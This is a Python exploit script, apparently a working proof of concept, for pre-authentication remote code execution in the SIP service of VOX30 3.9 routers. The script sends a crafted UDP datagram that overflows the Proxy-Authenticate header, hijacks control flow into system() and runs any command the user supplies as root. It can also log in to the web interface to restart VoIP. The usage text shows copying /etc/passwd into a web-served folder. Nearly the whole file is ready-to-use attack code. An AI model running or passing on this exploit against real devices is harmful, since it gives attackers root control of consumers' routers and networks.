#!/usr/bin/env python3
"""vgw_pwn_minimal.py - VOX30 3.9 vgw_app SIP RCE, minimal + SIP auto-restart.

Chain (live 2026-08-25): Proxy-Authenticate strncpy overflow at
vgw_app+0xC764C -> partial PC overwrite -> gadget @0xEE248
(add r0,sp,#0x60 ; bl system@plt) -> system(<entire datagram>) => root sh
executes it; the command rides in Call-ID and in the last LF-terminated body
line. No callback: verify manually, for example

    curl -H "Accept-Language: en" http://<target>/<file>

Usage:
    python3 vgw_pwn_minimal.py --target 192.168.1.93 "id"
    VOX30_WEB_PASSWORD=<label-password> python3 vgw_pwn_minimal.py \
        --target 192.168.1.93 "cat /etc/passwd > /tmp/www/p.txt"

The web login is only used to restart the VoIP service when UDP 5060 is down.
The exploit itself is pre-authenticated.
"""
import argparse
import hashlib
import hmac
import http.client
import json
import os
import re
import socket
import sys
import time

TGT = ""
PORT = 5060
WEB_USER = "vodafone"
WEB_PWD = ""
HDRS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en",
    "Accept-Encoding": "identity",
    "Connection": "close",
}
GAP, LAST = 15.0, [0.0]   # device rate limit: >=15 s between any two HTTP requests
say = lambda tag, msg: print(f"[{time.strftime('%H:%M:%S')}] [{tag}] {msg}", flush=True)
hx = lambda k, s_: hmac.new(k.encode(), s_.encode(), hashlib.sha256).hexdigest()


def sip_alive():
    """True iff udp/:5060 answers a benign OPTIONS with a SIP status line."""
    p = (b"OPTIONS sip:" + TGT.encode() + b" SIP/2.0\r\nVia: SIP/2.0/UDP 127.0.0.1:5061;b=m\r\nFrom: <s@a>;tag=m\r\n"
         b"To: <s@b>\r\nCall-ID: probe\r\nCSeq: 1 OPTIONS\r\nMax-Forwards: 70\r\nContent-Length: 0\r\n\r\n")
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(2.5)
    try:
        s.connect((TGT, PORT))
        s.send(p)
        return s.recv(2048).startswith(b"SIP/")
    except OSError:
        return False
    finally:
        s.close()


def web(method, path, body=None, extra=None):
    """One rate-limit-gapped web request with the mandatory browser headers."""
    time.sleep(max(0.0, GAP - (time.time() - LAST[0])))
    LAST[0] = time.time()
    c = http.client.HTTPConnection(TGT, 80, timeout=12)
    c.request(method, path, body=body, headers=dict(HDRS, **(extra or {})))
    r = c.getresponse()
    out = r.status, dict(r.getheaders()), r.read()
    c.close()
    return out


def restart_sip():
    """Authenticated VoIP-restart trigger + :5060 wait, max 5 min."""
    ts = str(int(time.time() * 1000))
    st, _, b = web("GET", "/login.html")
    m = re.search(rb"csrf_token\s*=\s*'([^']+)'", b)
    assert st == 200 and m, f"no login page/csrf_token (HTTP {st})"
    csrf = m.group(1).decode()
    st, _, b = web("GET", "/data/user_lang.json?_=" + ts, extra={"X-Requested-With": "XMLHttpRequest"})
    enc = {k: v for item in json.loads(b) for k, v in item.items()}["encryption_key"]
    st, hd, b = web("POST", f"/data/login.json?_={ts}&csrf_token={csrf}",
                    body=f"LoginName={WEB_USER}&LoginPWD={hx(enc, hx('$1$SERCOMM$', WEB_PWD))}",
                    extra={"X-Requested-With": "XMLHttpRequest", "Referer": f"http://{TGT}/login.html"})
    sid = re.search(r"session_id=([^;\s]+)", hd.get("Set-Cookie", ""))
    assert st == 200 and sid and b.strip().strip(b'"') in (b"1", b"[ ]"), f"login failed ({st}, {b[:40]!r})"
    cookie = f"session_id={sid.group(1)}"
    fm = re.search(rb"csrf_token\s*=\s*'([^']+)'", web("GET", "/main.html", extra={"Cookie": cookie})[2])
    csrf = fm.group(1).decode() if fm else csrf             # fresh per-session csrf
    st, _, b = web("GET", f"/js/phone_phone_settings.js?_={ts}&csrf_token={csrf}",
                   extra={"Cookie": cookie, "X-Requested-With": "XMLHttpRequest", "Referer": f"http://{TGT}/main.html"})
    assert st == 200, f"restart trigger returned HTTP {st}"
    say("+", f"VoIP restart triggered ({len(b)} B served) - polling :5060 (max 5 min) ...")
    deadline = time.time() + 300.0
    while time.time() < deadline and not sip_alive():
        time.sleep(10)
    assert sip_alive(), ":5060 never became responsive within 5 min"
    say("+", ":5060 alive - firing window open")


def fire(cmd, src):
    """Build overflow datagram + send ONCE; silence is EXPECTED (system() hijack)."""
    ip, c = TGT.encode(), cmd.encode()
    pa = b"C" * 16 + b"D" * 32 + b"\x48\xe2\x0e" + b" x"
    assert len(pa[:-2]) == 51          # -> 0xEE248
    dg = (b"OPTIONS sip:100@" + ip + b" SIP/2.0\r\nVia: SIP/2.0/UDP " + src + b":5061;branch=z9hG4bK-x4\r\n"
          b"From: <s@a>;tag=x4\r\nTo: <sip:100@" + ip + b">\r\nCSeq: 1 OPTIONS\r\nMax-Forwards: 70\r\nCall-ID: q;"
          + c + b";q7\r\nProxy-Authenticate: " + pa + b"\r\nContent-Length: 0\r\n\r\n" + c + b"\n")
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(2.5)
    try:
        s.connect((TGT, PORT))
        s.send(dg)
        try:
            note = f"unexpected reply: {s.recv(2048)[:60]!r}"
        except socket.timeout:
            note = "no response (expected)"
    except OSError as exc:
        note = "ICMP port unreachable" if isinstance(exc, ConnectionRefusedError) else f"send error: {exc!r}"
    s.close()
    say("+", f"FIRE done ({len(dg)} B) - {note}. Verify your command manually.")


def main():
    global TGT, PORT, WEB_USER, WEB_PWD
    ap = argparse.ArgumentParser(description="VOX30 3.9 vgw_app SIP RCE, minimal single-shot")
    ap.add_argument("command", help="shell command to run as root (no CR/LF/NUL)")
    ap.add_argument("--target", required=True, help="device IPv4")
    ap.add_argument("--port", type=int, default=5060, help="SIP/UDP port (default 5060)")
    ap.add_argument("--web-user", default="vodafone", help="web GUI user (default vodafone)")
    ap.add_argument("--web-password", default=os.environ.get("VOX30_WEB_PASSWORD", ""),
                    help="web GUI password (or set VOX30_WEB_PASSWORD); only needed to restart VoIP")
    args = ap.parse_args()

    if any(ch in args.command for ch in "\r\n\x00"):
        sys.exit("CR/LF/NUL are not allowed in the command (they break SIP framing)")

    TGT, PORT, WEB_USER, WEB_PWD = args.target, args.port, args.web_user, args.web_password

    d = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    d.connect((TGT, 9))
    src = d.getsockname()[0].encode()
    d.close()
    say("i", f"target udp/{TGT}:{PORT} | local {src.decode()} | cmd={args.command!r}")

    if sip_alive():
        say("+", ":5060 already alive - skipping restart trigger")
    else:
        if not WEB_PWD:
            sys.exit(":5060 is down and no web password was provided; set --web-password or VOX30_WEB_PASSWORD")
        say("i", ":5060 dead - restarting VoIP service via authenticated web plane ...")
        restart_sip()
    fire(args.command, src)


if __name__ == "__main__":
    main()
